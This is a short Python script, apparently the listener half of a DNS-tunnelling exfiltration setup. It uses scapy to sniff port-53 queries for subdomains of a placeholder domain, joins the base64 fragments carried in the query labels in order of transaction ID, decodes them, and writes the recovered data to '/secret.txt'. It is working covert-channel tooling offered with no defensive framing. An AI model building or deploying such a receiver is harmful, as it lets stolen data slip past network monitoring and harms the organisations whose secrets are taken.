from scapy.all import sniff, DNS, DNSQR
import base64, time, sys

BASE_DOMAIN = "doesnotexist.com"
TIMEOUT_SEC = 40
PCAP_FILTER = "udp and port 53"

def maybe_repad_base64(s: str) -> str:
    return s + ("=" * (-len(s) % 4))

def parse_chunk_from_pkt(pkt) -> tuple[int, str] | None:
    try:
        q_raw = pkt[DNSQR].qname.decode("utf-8").strip(".")
    except Exception:
        return None

    if not q_raw.lower().endswith("." + BASE_DOMAIN):
        return None

    labels = q_raw.split(".")
    if len(labels) < 3 or [l.lower() for l in labels[-2:]] != ["doesnotexist", "com"]:
        return None

    data_labels = labels[:-2]
    if not data_labels:
        return None

    chunk = "".join(data_labels)
    txid_int = int(pkt[DNS].id)   
    return (txid_int, chunk)

def collect_chunks(timeout_sec: int):
    parts: dict[int, str] = {}
    def cb(pkt):
        if pkt.haslayer(DNS) and pkt.haslayer(DNSQR):
            res = parse_chunk_from_pkt(pkt) 
            if res:
                txid, chunk = res
                parts.setdefault(txid, chunk)
    sniff(filter=PCAP_FILTER, prn=cb, store=False, timeout=timeout_sec)
    return parts

def main():
    print(f"[listener] Sniffing {TIMEOUT_SEC}s on UDP/53 for domain *.{BASE_DOMAIN}")
    parts = collect_chunks(TIMEOUT_SEC)
    if not parts:
        print("[listener] No matching packets received.", file=sys.stderr)
        sys.exit(2)

    # Reassemble by ascending TxID
    ordered_ids = sorted(parts.keys())
    b64_concat = "".join(parts[i] for i in ordered_ids)
    b64_padded = maybe_repad_base64(b64_concat)

    try:
        data = base64.urlsafe_b64decode(b64_padded.encode("ascii"))
    except Exception as e:
        print(f"[listener] Base64 decode failed: {e}", file=sys.stderr)
        sys.exit(3)

    # Write as UTF-8 text (Unicode safe). If fails, write as raw bytes.
    out_path = "/secret.txt"
    try:
        text = data.decode("utf-8")
        with open(out_path, "w", encoding="utf-8") as f:
            f.write(text)
        print(f"[listener] Wrote reconstructed Unicode text to {out_path} ({len(text)} chars).")
    except UnicodeDecodeError:
        with open(out_path, "wb") as f:
            f.write(data)
        print(f"[listener] Wrote reconstructed bytes to {out_path} ({len(data)} bytes).")

if __name__ == "__main__":
    main()
